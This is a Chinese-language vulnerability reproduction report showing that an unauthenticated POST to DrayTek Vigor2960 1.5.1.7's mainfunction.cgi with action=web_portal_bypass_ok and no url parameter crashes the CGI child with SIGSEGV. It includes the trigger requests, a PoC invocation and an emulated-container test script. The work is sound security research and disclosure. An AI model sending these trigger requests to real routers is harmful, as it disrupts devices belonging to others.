# VULN-webportalbypass-null-deref —— DrayTek Vigor2960 1.5.1.7 未认证 `web_portal_bypass_ok` 缺 `url` 参数触发 mainfunction.cgi SIGSEGV（复现报告）

## 1. 结论

**复现结果：PASS**

- 目标：DrayTek Vigor2960，固件 1.5.1.7（revision 8229，`/etc/version` = `Vigor2960 / 1.5.1.7_Beta / 1.0 / 2026-09-01 20:42:20`，来自 `V2960_1517.all`）；本地仿真镜像 `draytek-vigor2960:1.5.1.7`
- 漏洞组件：`/www/cgi-bin/mainfunction.cgi` 的 `action=web_portal_bypass_ok` 处理（handler vaddr 0x1d404），**无需会话**即可到达（登录前的 web portal 动作之一，不在通用认证门的覆盖范围里）
- 触发机理：handler 读 `url`、`is_android` 并生成 HTML 跳转页（meta refresh）。`url` 缺失时 handler 不做 NULL 检查就把 NULL 用在跳转页拼装上 → SIGSEGV
- 可观察现象（对照 → 触发，**全程不带 Cookie**）：
  - 对照：`action=web_portal_bypass_ok&url=http://example.com/&is_android=0` → HTTP 200，286 字节 HTML（`<meta http-equiv="refresh" content="0;url=http://example.com/">`），无新增 `signal 11`
  - 触发 1：`action=web_portal_bypass_ok`（无 `url`）→ HTTP **500**（lighttpd 错误页，369 字节）；容器 lighttpd 日志新增 `qemu: uncaught target signal 11 (Segmentation fault) - core dumped` / `cgi died, pid: ...`（`signal 11` 行计数 35 → 36）
  - 触发 2：`action=web_portal_bypass_ok&is_android=0`（无 `url`）→ HTTP 500（369 字节），计数 36 → 37
  - 存活：触发后 `GET /mobile/index.html` 仍 HTTP 200，9776 字节（只杀每请求的 CGI 子进程）
- 证据（本目录）：
  - `evidence/VULN-webportalbypass-null-deref.pcap` —— 50 帧真实 dumpcap 抓包（sha256 `51cce0d0187c6e11d20598f470df51a55087de33fc8256bc0ad914e6d497c3c1`，见 `evidence/SHA256SUMS`）
  - `poc/vuln-webportalbypass-null-deref.py` —— 独立可跑 PoC，末行 `REPRO_VERDICT: PASS ...`
  - 本报告
  - `repro-verify.sh` 结论：`REPRO_VERIFY: PASS`

## 2. 前置条件与边界

- **无需认证**：所有请求（含触发）都不带 Cookie，也不需要先登录或做任何前置状态变更
- 崩溃判据不是 HTTP 状态码（实测该请求在不同时点为 HTTP 500，或 HTTP 200 且 0 字节 body），而是**容器内 vendor lighttpd 日志新增 `signal 11` 记录**：
  `docker exec <容器> cat /fw/tmp/log/lighttpd/lighttpd.out`，统计含 `signal 11` 的行数，**用请求前后的增量**（本次运行起点非 0：35 行）
- 对照请求走正常路径，返回的 HTML 里 url 已被转义（hunt 阶段验证过无 XSS），本次只做正常 `http://example.com/` 对照
- 该崩溃是**每请求一个 CGI 子进程**的 SIGSEGV，lighttpd 主进程存活；不构成 web 服务持续不可用
- 依赖容器日志通道（PoC 用本机 `docker exec`；容器名默认 `vigor2960-1517`，可用 `--container` / `VIGOR_CONTAINER` 覆盖）；没有日志通道时判据不成立（PoC 会 FAIL）
- 明确规定不覆盖：真机；崩溃点精确指令（未做 gdb 回溯）；`url` 的 XSS（已被转义）；其它登录前 action

## 3. 复现环境

- 固件：`Vigor2960_v1.5.1.7.zip`（sha256 `996316fa351d41c31ab68de364e5bf88c3f332e5873adf5bf9d5a8fa44cad185`）内 `V2960_1517.all`（sha256 `3367ec205f75bc0e02182f45d87484f0192f8951cb52866861820208d203584c`）；UBIFS rootfs 解包到镜像 `/fw`
- 架构：ARM 32-bit EABI4 LSB（glibc 2.7），容器内 `qemu-arm-static` + `chroot /fw` 跑原厂 lighttpd（mod_cgi 调 `mainfunction.cgi`）；镜像内 `ulimit -c 0`（LAB_CORE=1 才开 core）
- 启动：`docker run -d --name vigor2960-1517 -p 127.0.0.1:18096:80 <镜像 1.5.1.7>`（本次验证实例为 127.0.0.1:18121），验证完 `docker rm -f`
- 容器内只有 lighttpd 在跑；本漏洞不依赖其它 daemon；本次未改任何 UCI 配置
- lighttpd 日志在容器内 `/fw/tmp/log/lighttpd/lighttpd.out`；仿真里崩溃日志前缀是 qemu-user 的 `qemu: uncaught target signal 11`

## 4. 复现步骤（可重跑）

```bash
KIT=/home/kali/ai/vul/kit
PROJ=/home/kali/ai/draytek_vigor2960_1.5.1.7
IMG=$(docker images --format '{{.Repository}}:{{.Tag}}' | grep ':1.5.1.7$' | head -1)
docker rm -f vigor2960-1517 2>/dev/null
docker run -d --name vigor2960-1517 -p 127.0.0.1:18096:80 "$IMG"
until curl -s --noproxy '*' -o /dev/null -w '%{http_code}' \
      http://127.0.0.1:18096/mobile/index.html | grep -q 200; do sleep 1; done
bash "$KIT/scripts/repro-verify.sh" "$PROJ/poc/vuln-webportalbypass-null-deref.py" \
     --target http://127.0.0.1:18096 --cve VULN-webportalbypass-null-deref \
     --project "$PROJ" --capture-port 18096 --update-manifest
docker rm -f vigor2960-1517
```

本次生成上述 PCAP 时实际用的宿主端口是 18121（抓包 filter `tcp port 18121`，见 `evidence/MAP.tsv`），容器名 `vigor2960-rv1`；换端口时把 `--target` 与 `--capture-port` 同步改掉即可。

PoC 用法：`REPRO_NONCE=RV-xxx python3 poc/vuln-webportalbypass-null-deref.py --target http://127.0.0.1:18096 --container vigor2960-1517`（`REPRO_NONCE` 由 `repro-verify.sh` 注入，PoC 把它放进每个请求的 `X-Repro-Nonce` 头）。

## 5. 判定依据（证据）

### 5.1 PCAP

- 文件：`evidence/VULN-webportalbypass-null-deref.pcap`，50 帧，18 kB，sha256 `51cce0d0187c6e11d20598f470df51a55087de33fc8256bc0ad914e6d497c3c1`
- 本次运行 nonce：`RV-df6da4e279d18f385d738fa1`（见 `MANIFEST.json`；PCAP 原始字节里可检索到它，证明抓包来自本次 PoC 运行）
- 抓包溯源（`evidence/MAP.tsv`）：iface=`any`，filter=`tcp port 18121`，started_at=`2026-12-22T04:08:46Z`，stopped_at=`2026-12-22T04:08:49Z`，tag=`rv-VULN-webportalbypass-null-deref-1797912526-2505275`
- 复核：`capinfos evidence/VULN-webportalbypass-null-deref.pcap`；`grep -a 'RV-df6da4e279d18f385d738fa1' evidence/VULN-webportalbypass-null-deref.pcap`
- 逐流摘要（`tshark -r ... -Y 'http.request'`，3 个 POST + 1 个 GET，全部无 Cookie，均有响应）：

| 帧 | 请求（POST `/cgi-bin/mainfunction.cgi`，解码后） | 响应帧 | 响应 |
|---|---|---|---|
| 6 | `action=web_portal_bypass_ok&url=http%3A%2F%2Fexample.com%2F&is_android=0&rtick=...`（对照） | 10 | 200，286 B HTML |
| 20 | `action=web_portal_bypass_ok&rtick=...`（触发 1，缺 `url`） | 22 | 500，369 B |
| 32 | `action=web_portal_bypass_ok&is_android=0&rtick=...`（触发 2，缺 `url`） | 34 | 500，369 B |
| 42 | GET `/mobile/index.html`（触发后存活检查） | 46 | 200，9776 B |

### 5.2 关键响应 / 日志

- 对照：HTTP 200，286 字节，正文
  `<HTML><HEAD><meta http-equiv="Cache-Control" ...><meta http-equiv="refresh" content="0;url=http://example.com/"><TITLE>Web Login Bypassing</TITLE></HEAD></HTML>`；`signal 11` 行计数 35 → 35
- 触发 1（无 `url`）：HTTP 500，369 字节 lighttpd 错误页；`signal 11` 行计数 35 → 36；新增日志原文：
  - `qemu: uncaught target signal 11 (Segmentation fault) - core dumped`
  - `(mod_cgi.c.601) cgi died, pid: ...`
- 触发 2（只给 `is_android`）：HTTP 500，369 字节；计数 36 → 37；同样新增 `qemu: uncaught target signal 11` / `cgi died`
- 触发后 `GET /mobile/index.html` → HTTP 200，9776 字节（lighttpd 主进程存活）
- PoC 每次请求都带 `X-Repro-Nonce: RV-df6da4e279d18f385d738fa1`（本次运行由 `repro-verify.sh` 生成），该值可在 PCAP 原始字节中检索到

## 6. 对照与判定标准

| 步骤 | 输入 | 预期 | 实测 |
|---|---|---|---|
| 前置 | `docker exec <容器> cat /fw/tmp/log/lighttpd/lighttpd.out` | 日志可读，取 `signal 11` 基线 | 35 行（起点非 0，故用增量） |
| 对照 | `url=http://example.com/&is_android=0`（无 Cookie） | 200，286 B HTML，无崩溃 | 200，286 B；计数 35 → 35 |
| 触发 1 | `action=web_portal_bypass_ok`（缺 `url`，无 Cookie） | 500 或 200/0B，日志 +1 | 500，369 B；计数 35 → 36 |
| 触发 2 | `action=web_portal_bypass_ok&is_android=0`（缺 `url`，无 Cookie） | 500 或 200/0B，日志 +1 | 500，369 B；计数 36 → 37 |
| 存活 | 触发后 `GET /mobile/index.html` | lighttpd 仍服务 | 200，9776 B |

## 7. 没测 / 未成功的部分（如实边界）

- 崩溃判据是「HTTP 500 / 200 空 body + 容器 lighttpd 日志新增 `signal 11` 行」，**未做 gdb 回溯**定位具体空指针指令
- 只在 Docker + qemu-user 固件仿真（`chroot /fw`，仅 vendor lighttpd + mainfunction.cgi）验证，未上真机；未验证其他固件版本
- 只验证了缺 `url` 的两条路径（裸请求、仅 `is_android`）；未测空字符串 `url=` 的行为
- 未重复 `url` 的 XSS 测试（hunt 阶段验证过引号和尖括号被百分号编码，无 XSS；本复现不做 XSS 主张）
- 只做了单次触发（每路径 1 次），未做重复/压测；影响限于每请求 CGI 子进程崩溃（lighttpd 存活）
- `evidence/VULN-webportalbypass-null-deref.pcap` 里可见对照请求的示例 URL 与固定 HTML 页，不含凭据（请求全程无 Cookie）
- hunt 阶段证据（sealed JSON，无 PCAP）在归档目录 `../draytek_vigor2960_1.5.1.7_hunt3/hunt/findings/VULN-webportalbypass-null-deref.md`，与本复现交付互相独立

## 8. 参考

- 本固件静态分析：`mainfunction.cgi` handler vaddr 0x1d404（action 表项 `web_portal_bypass_ok`）；参数 `url` / `is_android`；模板 `<meta http-equiv="refresh" content="0;url=%s">`。反汇编存档 `../draytek_vigor2960_1.5.1.7_build/work/dis17.txt`
- 相关 prior art：NVD 关键词检索未见同名 action 的公告
- CWE-476: NULL Pointer Dereference
